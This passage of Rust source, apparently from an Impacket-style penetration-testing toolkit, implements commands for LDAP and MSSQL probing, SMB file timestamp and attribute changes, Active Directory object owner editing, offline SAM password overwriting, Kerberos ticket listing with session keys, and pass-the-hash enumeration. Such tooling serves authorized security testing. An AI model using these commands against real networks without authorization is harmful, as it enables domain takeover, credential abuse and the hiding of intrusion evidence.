    while i < args.len() {
        match args[i].as_str() {
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            _ => i += 1,
        }
    }
    let addr = format!("{}:{}", target, port);
    println!("[*] Connecting to LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] TCP connect error: {}", e);
            std::process::exit(1);
        }
    };
    println!("[*] Querying RootDSE...");
    let attrs = [
        "supportedLDAPVersion",
        "supportedSASLMechanisms",
        "supportedCapabilities",
        "ldapServiceName",
        "domainFunctionality",
        "defaultNamingContext",
        "dnsHostName",
        "serverName",
    ];
    let res = client.search("", SearchScope::BaseObject, b"(objectClass=*)", &attrs);
    let entries = match res {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] RootDSE search failed: {}", e);
            std::process::exit(1);
        }
    };
    if let Some(dse) = entries.first() {
        println!("\n=== LDAP Server RootDSE Status ===");
        if let Some(dns) = dse.get_string("dnsHostName") {
            println!("  DNS Host Name            : {}", dns);
        }
        if let Some(srv) = dse.get_string("serverName") {
            println!("  Server Name              : {}", srv);
        }
        if let Some(dnc) = dse.get_string("defaultNamingContext") {
            println!("  Default Naming Context   : {}", dnc);
        }
        if let Some(svc) = dse.get_string("ldapServiceName") {
            println!("  Service Name             : {}", svc);
        }
        if let Some(df) = dse.get_string("domainFunctionality") {
            println!("  Domain Functionality     : Level {}", df);
        }
        let sasl = dse.get_all_strings("supportedSASLMechanisms");
        if !sasl.is_empty() {
            println!("  Supported SASL Mech      : {}", sasl.join(", "));
        }
        let ldap_vers = dse.get_all_strings("supportedLDAPVersion");
        if !ldap_vers.is_empty() {
            println!("  Supported LDAP Versions  : {}", ldap_vers.join(", "));
        }
    }
    println!("\n[*] Probing LDAP Signing Requirements...");
    let anon_bind = client.bind_simple("", "");
    match anon_bind {
        Ok(_) => {
            println!("  Anonymous Bind           : ACCEPTED");
            println!("  LDAP Signing Enforcement : NOT ENFORCED (Vulnerable to NTLM Relay)");
        }
        Err(ref e) => {
            let err_msg = e.to_string();
            if err_msg.contains("strongAuthRequired") || err_msg.contains("8") {
                println!("  Anonymous Bind           : REJECTED (strongAuthRequired)");
                println!("  LDAP Signing Enforcement : REQUIRED / ENFORCED");
            } else {
                println!("  Anonymous Bind           : REJECTED ({})", err_msg);
                println!("  LDAP Signing Enforcement : UNCERTAIN / AUTH REQUIRED");
            }
        }
    }
}

fn cmd_get_arch(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs getArch <TARGET> [port]");
        std::process::exit(1);
    }
    let target = &args[0];
    let port: u16 = if args.len() > 1 {
        args[1].parse().unwrap_or(135)
    } else {
        135
    };
    println!("[*] Probing remote OS architecture via DCE/RPC NDR64 syntax at {}:{}...", target, port);
    match get_arch_live(target, port, DEFAULT_TIMEOUT) {
        Ok(arch) => {
            println!("[+] Target: {}:{}", target, port);
            println!("[+] Remote Architecture: {}", arch);
        }
        Err(e) => {
            eprintln!("[-] getArch failed: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_machine_role(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs machine_role <TARGET> [-hashes LM:NT]");
        std::process::exit(1);
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };
    println!("[*] Connecting to MS-WKST over \\PIPE\\wkssvc at {}...", spec.effective_target_ip());
    let transport = match open_pipe_transport(&spec, "wkssvc", IFACE_WKST) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Failed connecting to \\PIPE\\wkssvc: {}", e);
            std::process::exit(1);
        }
    };
    let mut client = WkstClient::new(transport);
    let (join_name, join_status) = match client.get_join_information("") {
        Ok(r) => r,
        Err(e) => {
            eprintln!("[-] NetrGetJoinInformation failed: {}", e);
            std::process::exit(1);
        }
    };
    let info = client.get_info("").ok();
    println!("\n=== Remote Machine Role & Domain Status ===");
    println!("  Target Host              : {}", spec.effective_target_ip());
    if let Some(ref inf) = info {
        println!("  Computer Name            : {}", inf.computer_name);
        println!("  LAN Group / Domain       : {}", inf.langroup);
        println!("  OS Version               : {}.{} (Platform ID {})", inf.ver_major, inf.ver_minor, inf.platform_id);
    }
    println!("  Join Status              : {}", join_status.name());
    println!("  Domain / Workgroup Name  : {}", join_name);
}

fn cmd_mssqlinstance(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs mssqlinstance <TARGET> [-port 1434]");
        std::process::exit(1);
    }
    let target = &args[0];
    let mut port: u16 = 1434;
    let mut i = 1;
    while i < args.len() {
        if args[i] == "-port" && i + 1 < args.len() {
            if let Ok(p) = args[i + 1].parse() {
                port = p;
            }
            i += 2;
        } else {
            i += 1;
        }
    }
    println!("[*] Sending [MC-SQLR] discovery request to UDP/{}:{}...", target, port);
    let instances = match impacket_mssql::query_sql_instances_udp(target, port, DEFAULT_TIMEOUT) {
        Ok(inst) => inst,
        Err(e) => {
            eprintln!("[-] SQL Browser query failed: {}", e);
            std::process::exit(1);
        }
    };
    if instances.is_empty() {
        println!("[-] No SQL Server instances reported by SQL Browser at {}.", target);
        return;
    }
    println!("\nDiscovered {} SQL Server instance(s) at {}:", instances.len(), target);
    for (idx, inst) in instances.iter().enumerate() {
        println!("\nInstance #{}", idx + 1);
        println!("  Server Name    : {}", inst.server_name);
        println!("  Instance Name  : {}", inst.instance_name);
        println!("  Clustered      : {}", if inst.is_clustered { "Yes" } else { "No" });
        println!("  Version        : {}", inst.version);
        if let Some(tcp) = inst.tcp_port {
            println!("  TCP Port       : {}", tcp);
        }
        if let Some(ref np) = inst.named_pipe {
            println!("  Named Pipe     : {}", np);
        }
    }
}

fn cmd_check_mssql_status(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs checkMSSQLStatus <TARGET> [-port 1433]");
        std::process::exit(1);
    }
    use std::net::{SocketAddr, TcpStream, ToSocketAddrs};
    let target = &args[0];
    let mut port: u16 = 1433;
    let mut i = 1;
    while i < args.len() {
        if args[i] == "-port" && i + 1 < args.len() {
            if let Ok(p) = args[i + 1].parse() {
                port = p;
            }
            i += 2;
        } else {
            i += 1;
        }
    }
    let addr_str = format!("{}:{}", target, port);
    println!("[*] Connecting to MSSQL TDS server at {}...", addr_str);
    let sock_addr: SocketAddr = match addr_str.to_socket_addrs().ok().and_then(|mut iter| iter.next()) {
        Some(a) => a,
        None => {
            eprintln!("[-] Failed to resolve address: {}", addr_str);
            std::process::exit(1);
        }
    };
    let mut stream = match TcpStream::connect_timeout(&sock_addr, DEFAULT_TIMEOUT) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] TCP connection failed: {}", e);
            std::process::exit(1);
        }
    };
    let _ = stream.set_read_timeout(Some(DEFAULT_TIMEOUT));
    let _ = stream.set_write_timeout(Some(DEFAULT_TIMEOUT));

    let prelogin_payload = impacket_mssql::build_prelogin_request(impacket_mssql::encrypt_mode::ENCRYPT_NOT_SUP);
    if let Err(e) = impacket_mssql::write_tds_message(
        &mut stream,
        impacket_mssql::packet_type::PRE_LOGIN,
        &prelogin_payload,
        impacket_mssql::DEFAULT_PACKET_SIZE,
    ) {
        eprintln!("[-] Failed sending PRELOGIN message: {}", e);
        std::process::exit(1);
    }
    let (hdr, resp_body) = match impacket_mssql::read_tds_packet(&mut stream) {
        Ok(res) => res,
        Err(e) => {
            eprintln!("[-] Failed reading PRELOGIN response: {}", e);
            std::process::exit(1);
        }
    };
    if hdr.ptype != impacket_mssql::packet_type::TABULAR_RESULT {
        eprintln!("[-] Unexpected TDS packet type: 0x{:02X}", hdr.ptype);
    }
    let prelogin_resp = match impacket_mssql::parse_prelogin_response(&resp_body) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("[-] Failed parsing PRELOGIN response: {}", e);
            std::process::exit(1);
        }
    };
    let v = prelogin_resp.version;
    let enc_desc = match prelogin_resp.encryption {
        impacket_mssql::encrypt_mode::ENCRYPT_OFF => "ENCRYPT_OFF (0x00) - Unencrypted / Cleartext allowed (Vulnerable to relay/interception)",
        impacket_mssql::encrypt_mode::ENCRYPT_ON => "ENCRYPT_ON (0x01) - Encryption enabled",
        impacket_mssql::encrypt_mode::ENCRYPT_NOT_SUP => "ENCRYPT_NOT_SUP (0x02) - Encryption not supported",
        impacket_mssql::encrypt_mode::ENCRYPT_REQ => "ENCRYPT_REQ (0x03) - Mandatory encryption enforced",
        _ => "Unknown",
    };
    println!("\n=== MSSQL TDS Status Assessment ===");
    println!("  Target Address           : {}", addr_str);
    println!("  Server Version           : {}.{}.{} (Raw build {})", v[0], v[1], u16::from_be_bytes([v[2], v[3]]), u16::from_be_bytes([v[4], v[5]]));
    println!("  TLS Encryption Mode      : {}", enc_desc);
    println!("  MARS Support             : {}", if prelogin_resp.mars != 0 { "Enabled" } else { "Disabled" });
}

fn parse_iso8601_to_unix(s: &str) -> Option<u64> {
    let clean = s.trim().trim_end_matches('Z');
    let (date_part, time_part) = if let Some(idx) = clean.find('T') {
        (&clean[..idx], &clean[idx + 1..])
    } else if let Some(idx) = clean.find(' ') {
        (&clean[..idx], &clean[idx + 1..])
    } else {
        (clean, "00:00:00")
    };
    let date_segs: Vec<&str> = date_part.split('-').collect();
    if date_segs.len() != 3 {
        return None;
    }
    let year: i64 = date_segs[0].parse().ok()?;
    let month: i64 = date_segs[1].parse().ok()?;
    let day: i64 = date_segs[2].parse().ok()?;

    let time_segs: Vec<&str> = time_part.split(':').collect();
    let hour: i64 = time_segs.first().and_then(|s| s.parse().ok()).unwrap_or(0);
    let min: i64 = time_segs.get(1).and_then(|s| s.parse().ok()).unwrap_or(0);
    let sec: i64 = time_segs.get(2).and_then(|s| s.parse().ok()).unwrap_or(0);

    let mut days = 0i64;
    for y in 1970..year {
        let leap = (y % 4 == 0 && y % 100 != 0) || (y % 400 == 0);
        days += if leap { 366 } else { 365 };
    }
    let leap_cur = (year % 4 == 0 && year % 100 != 0) || (year % 400 == 0);
    let month_days = [31, if leap_cur { 29 } else { 28 }, 31, 30, 31, 30, 31, 31, 30, 31, 30, 31];
    for m in 1..month {
        days += month_days[(m - 1) as usize];
    }
    days += day - 1;

    let total_secs = days * 86400 + hour * 3600 + min * 60 + sec;
    if total_secs < 0 {
        None
    } else {
        Some(total_secs as u64)
    }
}

fn cmd_filetime(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs filetime <RAW_FILETIME | ISO8601_TIMESTAMP>");
        eprintln!("   or: impacket-rs filetime <TARGET> <SHARE> <PATH> [-set <FILETIME | ISO8601>]");
        std::process::exit(1);
    }
    if args.len() == 1 {
        let arg = &args[0];
        if let Ok(raw) = arg.parse::<u64>() {
            let ft = FileTime(raw);
            let iso = ft.to_unix_secs().map(format_unix_timestamp).unwrap_or_else(|| "<invalid>".into());
            println!("Raw FILETIME (100ns) : {}", raw);
            println!("Hex representation   : 0x{:016X}", raw);
            println!("UTC ISO 8601 Date    : {}", iso);
        } else if let Some(unix) = parse_iso8601_to_unix(arg) {
            let ft = FileTime::from_unix_secs(unix);
            println!("Input Timestamp      : {}", arg);
            println!("Unix Epoch Seconds   : {}", unix);
            println!("Raw FILETIME (100ns) : {}", ft.0);
            println!("Hex representation   : 0x{:016X}", ft.0);
        } else {
            eprintln!("[-] Unrecognized timestamp format: '{}'", arg);
            std::process::exit(1);
        }
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };
    let positionals = positionals_after_target(args);
    if positionals.len() < 2 {
        eprintln!("Usage: impacket-rs filetime <TARGET> <SHARE> <PATH> [-set <TIME>]");
        std::process::exit(1);
    }
    let share = &positionals[0];
    let path = &positionals[1];

    let mut set_val: Option<u64> = None;
    let mut i = 1;
    while i < args.len() {
        if (args[i] == "-set" || args[i] == "--set") && i + 1 < args.len() {
            let val_str = &args[i + 1];
            if let Ok(raw) = val_str.parse::<u64>() {
                set_val = Some(raw);
            } else if let Some(unix) = parse_iso8601_to_unix(val_str) {
                set_val = Some(FileTime::from_unix_secs(unix).0);
            } else {
                eprintln!("[-] Invalid timestamp to set: '{}'", val_str);
                std::process::exit(1);
            }
            i += 2;
        } else {
            i += 1;
        }
    }

    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let host = spec.effective_target_ip();
    let mut conn = match impacket_smb::SmbConnection::connect(host, 445, spec.compat_profile, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] SMB connect error: {}", e);
            std::process::exit(1);
        }
    };
    if let Err(e) = conn.login(&spec.domain, &spec.username, &cred, "impacket-rs") {
        eprintln!("[-] SMB authentication failed: {}", e);
        std::process::exit(1);
    }
    if let Err(e) = conn.tree_connect_share(host, share) {
        eprintln!("[-] Failed connecting to share '\\\\{}\\{}': {}", host, share, e);
        std::process::exit(1);
    }

    if let Some(new_time) = set_val {
        println!("[*] Updating timestamps for '\\\\{}\\{}\\{}' to {} (0x{:016X})...", host, share, path, new_time, new_time);
        let mut info = match conn.get_file_basic_info_by_path(path) {
            Ok(inf) => inf,
            Err(e) => {
                eprintln!("[-] Failed reading current file timestamps: {}", e);
                std::process::exit(1);
            }
        };
        info.creation_time = new_time;
        info.last_access_time = new_time;
        info.last_write_time = new_time;
        info.change_time = new_time;
        if let Err(e) = conn.set_file_basic_info_by_path(path, &info) {
            eprintln!("[-] Failed setting file timestamps: {}", e);
            std::process::exit(1);
        }
        println!("[+] Timestamps successfully updated!");
    } else {
        println!("[*] Querying timestamps for '\\\\{}\\{}\\{}'...", host, share, path);
        let info = match conn.get_file_basic_info_by_path(path) {
            Ok(inf) => inf,
            Err(e) => {
                eprintln!("[-] Failed querying file timestamps: {}", e);
                std::process::exit(1);
            }
        };
        let fmt = |ft: u64| {
            FileTime(ft).to_unix_secs().map(format_unix_timestamp).unwrap_or_else(|| "<never>".into())
        };
        println!("\nFileBasicInformation for '\\\\{}\\{}\\{}':", host, share, path);
        println!("  Creation Time    : {} (raw: {})", fmt(info.creation_time), info.creation_time);
        println!("  Last Access Time : {} (raw: {})", fmt(info.last_access_time), info.last_access_time);
        println!("  Last Write Time  : {} (raw: {})", fmt(info.last_write_time), info.last_write_time);
        println!("  Change Time      : {} (raw: {})", fmt(info.change_time), info.change_time);
        println!("  Attributes Mask  : 0x{:08X}", info.file_attributes);
    }
}

fn cmd_attrib(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs attrib <TARGET> <SHARE> <PATH> [+/-R] [+/-H] [+/-S] [+/-A]");
        std::process::exit(1);
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };
    let positionals = positionals_after_target(args);
    if positionals.len() < 2 {
        eprintln!("Usage: impacket-rs attrib <TARGET> <SHARE> <PATH> [modifiers...]");
        std::process::exit(1);
    }
    let share = &positionals[0];
    let path = &positionals[1];

    let mut modifiers = Vec::new();
    for a in &args[1..] {
        if a.starts_with('+') || a.starts_with('-') {
            let ch = a[1..].to_uppercase();
            if ch == "R" || ch == "H" || ch == "S" || ch == "A" {
                modifiers.push((a.starts_with('+'), ch));
            }
        }
    }

    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let host = spec.effective_target_ip();
    let mut conn = match impacket_smb::SmbConnection::connect(host, 445, spec.compat_profile, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] SMB connect error: {}", e);
            std::process::exit(1);
        }
    };
    if let Err(e) = conn.login(&spec.domain, &spec.username, &cred, "impacket-rs") {
        eprintln!("[-] SMB authentication failed: {}", e);
        std::process::exit(1);
    }
    if let Err(e) = conn.tree_connect_share(host, share) {
        eprintln!("[-] Failed connecting to share '\\\\{}\\{}': {}", host, share, e);
        std::process::exit(1);
    }

    let mut info = match conn.get_file_basic_info_by_path(path) {
        Ok(inf) => inf,
        Err(e) => {
            eprintln!("[-] Failed reading attributes for '{}\\{}': {}", share, path, e);
            std::process::exit(1);
        }
    };

    if modifiers.is_empty() {
        let r = (info.file_attributes & impacket_smb::file_attributes::READONLY) != 0;
        let h = (info.file_attributes & impacket_smb::file_attributes::HIDDEN) != 0;
        let s = (info.file_attributes & impacket_smb::file_attributes::SYSTEM) != 0;
        let a = (info.file_attributes & impacket_smb::file_attributes::ARCHIVE) != 0;
        println!(
            "{}{}{}{}\t\\\\{}\\{}\\{}",
            if a { "A" } else { " " },
            if s { "S" } else { " " },
            if h { "H" } else { " " },
            if r { "R" } else { " " },
            host, share, path
        );
    } else {
        println!("[*] Modifying attributes for '\\\\{}\\{}\\{}'...", host, share, path);
        for (set, flag) in modifiers {
            let mask = match flag.as_str() {
                "R" => impacket_smb::file_attributes::READONLY,
                "H" => impacket_smb::file_attributes::HIDDEN,
                "S" => impacket_smb::file_attributes::SYSTEM,
                "A" => impacket_smb::file_attributes::ARCHIVE,
                _ => 0,
            };
            if set {
                info.file_attributes |= mask;
                println!("  [+] Added +{}", flag);
            } else {
                info.file_attributes &= !mask;
                println!("  [-] Cleared -{}", flag);
            }
        }
        if let Err(e) = conn.set_file_basic_info_by_path(path, &info) {
            eprintln!("[-] Failed writing updated attributes: {}", e);
            std::process::exit(1);
        }
        println!("[+] Attributes successfully applied (mask: 0x{:08X})", info.file_attributes);
    }
}

fn cmd_owneredit(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs owneredit <TARGET> -dn <OBJECT_DN> [-action <query|set>] [-new-owner <SID>]");
        std::process::exit(1);
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };
    let mut target_dn: Option<String> = None;
    let mut action = "query";
    let mut new_owner: Option<String> = None;
    let mut port: u16 = 389;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-dn" if i + 1 < args.len() => {
                target_dn = Some(args[i + 1].clone());
                i += 2;
            }
            "-action" if i + 1 < args.len() => {
                action = args[i + 1].as_str();
                i += 2;
            }
            "-new-owner" if i + 1 < args.len() => {
                new_owner = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            _ => i += 1,
        }
    }

    let dn = match target_dn {
        Some(d) => d,
        None => {
            eprintln!("[-] Missing mandatory object DN: provide -dn <DN>");
            std::process::exit(1);
        }
    };

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);
    println!("[*] Connecting to LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed connecting to LDAP: {}", e);
            std::process::exit(1);
        }
    };
    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };
    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Binding as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] Bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful");
    }

    let mut sd = match read_dacl(&mut client, &dn) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Failed reading SecurityDescriptor on '{}': {}", dn, e);
            std::process::exit(1);
        }
    };

    if let Some(ref current_owner) = sd.owner_sid {
        println!("[+] Target Object DN     : {}", dn);
        println!("[+] Current Owner SID    : {}", current_owner);
    } else {
        println!("[*] Object has no explicit owner SID.");
    }

    if action.eq_ignore_ascii_case("set") {
        let sid_str = match new_owner {
            Some(s) => s,
            None => {
                eprintln!("[-] Set action requires -new-owner <SID>");
                std::process::exit(1);
            }
        };
        let new_sid = match RpcSid::parse(&sid_str) {
            Ok(s) => s,
            Err(e) => {
                eprintln!("[-] Invalid SID string '{}': {}", sid_str, e);
                std::process::exit(1);
            }
        };
        println!("[*] Setting new owner to {}...", new_sid);
        sd.owner_sid = Some(new_sid.clone());
        if let Err(e) = write_dacl(&mut client, &dn, &sd) {
            eprintln!("[-] Failed writing updated SecurityDescriptor: {}", e);
            std::process::exit(1);
        }
        println!("[+] Owner successfully modified to {}!", new_sid);
    }
}

fn cmd_samedit(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs samedit -sam <SAM_FILE> -system <SYSTEM_FILE> -user <USERNAME> -password <NEW_PASSWORD> [-out <OUTPUT_FILE>]");
        std::process::exit(1);
    }
    let mut sam_path: Option<String> = None;
    let mut system_path: Option<String> = None;
    let mut username: Option<String> = None;
    let mut new_password: Option<String> = None;
    let mut output_path: Option<String> = None;

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-sam" if i + 1 < args.len() => {
                sam_path = Some(args[i + 1].clone());
                i += 2;
            }
            "-system" if i + 1 < args.len() => {
                system_path = Some(args[i + 1].clone());
                i += 2;
            }
            "-user" if i + 1 < args.len() => {
                username = Some(args[i + 1].clone());
                i += 2;
            }
            "-password" | "-pass" if i + 1 < args.len() => {
                new_password = Some(args[i + 1].clone());
                i += 2;
            }
            "-out" if i + 1 < args.len() => {
                output_path = Some(args[i + 1].clone());
                i += 2;
            }
            _ => i += 1,
        }
    }

    let sam_file = match sam_path {
        Some(s) => s,
        None => {
            eprintln!("[-] Missing mandatory argument: -sam <SAM_FILE>");
            std::process::exit(1);
        }
    };
    let system_file = match system_path {
        Some(s) => s,
        None => {
            eprintln!("[-] Missing mandatory argument: -system <SYSTEM_FILE>");
            std::process::exit(1);
        }
    };
    let target_user = match username {
        Some(u) => u,
        None => {
            eprintln!("[-] Missing mandatory argument: -user <USERNAME>");
            std::process::exit(1);
        }
    };
    let new_pass = match new_password {
        Some(p) => p,
        None => {
            eprintln!("[-] Missing mandatory argument: -password <NEW_PASSWORD>");
            std::process::exit(1);
        }
    };

    println!("[*] Reading SAM hive from '{}'...", sam_file);
    let mut sam_bytes = match std::fs::read(&sam_file) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] Failed reading SAM file: {}", e);
            std::process::exit(1);
        }
    };
    println!("[*] Reading SYSTEM hive from '{}'...", system_file);
    let system_bytes = match std::fs::read(&system_file) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] Failed reading SYSTEM file: {}", e);
            std::process::exit(1);
        }
    };

    println!("[*] Updating NT password hash in-place for local user '{}'...", target_user);
    let rid = match impacket_sam::update_sam_user_password(&mut sam_bytes, &system_bytes, &target_user, &new_pass) {
        Ok(r) => r,
        Err(e) => {
            eprintln!("[-] Failed modifying SAM user password: {}", e);
            std::process::exit(1);
        }
    };

    let target_save = output_path.as_ref().unwrap_or(&sam_file);
    if let Err(e) = std::fs::write(target_save, &sam_bytes) {
        eprintln!("[-] Failed saving modified SAM hive to '{}': {}", target_save, e);
        std::process::exit(1);
    }
    println!("[+] Password for user '{}' (RID {}) successfully changed!", target_user, rid);
    println!("[+] Updated SAM hive saved to '{}'", target_save);
}

fn cmd_klist(args: &[String]) {
    use impacket_core::encode_hex;
    use impacket_krb5::ccache::CCache;
    use std::env;
    use std::path::Path;

    print!("{}", version::BANNER);

    let ticket_path = if !args.is_empty() && !args[0].starts_with('-') {
        args[0].clone()
    } else if let Ok(env_path) = env::var("KRB5CCNAME") {
        env_path.trim_start_matches("FILE:").to_string()
    } else {
        let candidates = vec![
            "administrator.ccache".to_string(),
            "ticket.ccache".to_string(),
            "ticket.kirbi".to_string(),
        ];
        match candidates.into_iter().find(|p| Path::new(p).exists()) {
            Some(p) => p,
            None => {
                println!("Usage: impacket-rs klist [TICKET_FILE]");
                println!("  Lists cached Kerberos tickets, principals, validity, encryption types, and flags.");
                println!("  Reads from TICKET_FILE, $KRB5CCNAME, or default local ccache.");
                return;
            }
        }
    };

    println!("[*] Reading ticket cache from '{}'...", ticket_path);
    let raw_bytes = match std::fs::read(&ticket_path) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] Cannot read '{}': {}", ticket_path, e);
            std::process::exit(1);
        }
    };

    let (format_name, ccache) = if raw_bytes.first() == Some(&0x76) {
        let c = match CCache::from_kirbi(&raw_bytes) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed parsing Mimikatz .kirbi container: {}", e);
                std::process::exit(1);
            }
        };
        ("Windows Mimikatz .kirbi (KRB-CRED)", c)
    } else {
        let c = match CCache::parse(&raw_bytes) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed parsing MIT .ccache v4: {}", e);
                std::process::exit(1);
            }
        };
        ("MIT Kerberos .ccache v4", c)
    };

    println!("Ticket cache     : {} ({})", ticket_path, format_name);
    println!("Default principal: {}", ccache.primary_principal.to_display_string());
    println!("Valid Credentials: {}", ccache.credentials.len());
    println!();
    println!("{:<20} {:<20} {:<30}", "Valid starting", "Expires", "Service principal");
    println!("{}", "-".repeat(78));

    for cred in &ccache.credentials {
        let start_str = format_unix_timestamp(cred.times.starttime as u64);
        let end_str = format_unix_timestamp(cred.times.endtime as u64);
        let renew_str = if cred.times.renew_till > 0 {
            format_unix_timestamp(cred.times.renew_till as u64)
        } else {
            "None".to_string()
        };

        let etype_name = match cred.key.keytype {
            18 => "aes256-cts-hmac-sha1-96 (18)",
            17 => "aes128-cts-hmac-sha1-96 (17)",
            23 => "rc4-hmac (23)",
            1 => "des-cbc-crc (1)",
            3 => "des-cbc-md5 (3)",
            _ => "unknown",
        };

        let mut flags = Vec::new();
        if cred.ticket_flags & 0x4000_0000 != 0 { flags.push("FORWARDABLE"); }
        if cred.ticket_flags & 0x2000_0000 != 0 { flags.push("FORWARDED"); }
        if cred.ticket_flags & 0x1000_0000 != 0 { flags.push("PROXIABLE"); }
        if cred.ticket_flags & 0x0800_0000 != 0 { flags.push("PROXY"); }
        if cred.ticket_flags & 0x0400_0000 != 0 { flags.push("MAY-POSTDATE"); }
        if cred.ticket_flags & 0x0200_0000 != 0 { flags.push("POSTDATED"); }
        if cred.ticket_flags & 0x0100_0000 != 0 { flags.push("INVALID"); }
        if cred.ticket_flags & 0x0080_0000 != 0 { flags.push("RENEWABLE"); }
        if cred.ticket_flags & 0x0040_0000 != 0 { flags.push("INITIAL"); }
        if cred.ticket_flags & 0x0020_0000 != 0 { flags.push("PRE-AUTHENT"); }
        if cred.ticket_flags & 0x0010_0000 != 0 { flags.push("HW-AUTHENT"); }
        if cred.ticket_flags & 0x0004_0000 != 0 { flags.push("OK-AS-DELEGATE"); }
        let flags_str = if flags.is_empty() { "none".to_string() } else { flags.join(", ") };

        println!("{:<20} {:<20} {:<30}", start_str, end_str, cred.server.to_display_string());
        println!("    Renew until : {}", renew_str);
        println!("    Ticket Flags: {}", flags_str);
        println!("    Etype       : {}", etype_name);
        println!("    Ticket Size : {} bytes", cred.ticket.len());
        if !cred.key.keyvalue.is_empty() {
            println!("    Session Key : {}", encode_hex(&cred.key.keyvalue));
        }
        println!();
    }
}

fn cmd_net(args: &[String]) {
    const MAXIMUM_ALLOWED: u32 = 0x0200_0000;

    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs net <action> <TARGET> [options]");
        println!("  Remote Windows net.exe administrative CLI over MS-SAMR and MS-SRVS");
        println!();
        println!("Actions:");
        println!("  user       [TARGET] [-name <USER>]         Enumerate users or inspect user details");
        println!("  group      [TARGET] [-name <GROUP>]        Enumerate global groups or group members");
        println!("  localgroup [TARGET] [-name <LOCALGROUP>]   Enumerate local groups or alias members");
        println!("  share      [TARGET]                        Enumerate SMB shares");
        println!("  session    [TARGET]                        Enumerate active SMB server sessions");
        println!();
        println!("Options:");
        println!("  -hashes LM:NT      NTLM pass-the-hash authentication");
        println!("  -port <PORT>       Target port (default 445)");
        return;
    }

    let mut action = "";
    let mut target_arg: Option<String> = None;
    let mut filter_name: Option<String> = None;

    let mut rest_args = Vec::new();
    let mut i = 0;
    while i < args.len() {
        let arg = &args[i];
        if action.is_empty() && matches!(arg.to_ascii_lowercase().as_str(), "user" | "group" | "localgroup" | "share" | "session") {
            action = match arg.to_ascii_lowercase().as_str() {
                "user" => "user",
                "group" => "group",
                "localgroup" => "localgroup",
                "share" => "share",
                "session" => "session",
                _ => "",
            };
            i += 1;
        } else if (arg == "-name" || arg == "-user" || arg == "-group") && i + 1 < args.len() {
            filter_name = Some(args[i + 1].clone());
            i += 2;
        } else if !arg.starts_with('-') && target_arg.is_none() {
            target_arg = Some(arg.clone());
            rest_args.push(arg.clone());
            i += 1;
        } else {
            rest_args.push(arg.clone());
            i += 1;
        }
    }

    if action.is_empty() {
        action = "user";
    }

    let spec = match parse_target_with_hashes(&rest_args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Target error: {}", e);
            std::process::exit(1);
        }
    };

    match action {
        "user" => {
            let transport = match open_pipe_transport(&spec, "samr", IFACE_SAMR) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed connecting to \\PIPE\\samr: {}", e);
                    std::process::exit(1);
                }
            };
            let mut client = SamrClient::new(transport);
            let srv_name = format!(r"\\{}", spec.effective_target_ip());
            let srv_handle = match client.connect5(&srv_name, MAXIMUM_ALLOWED) {
                Ok(h) => h,
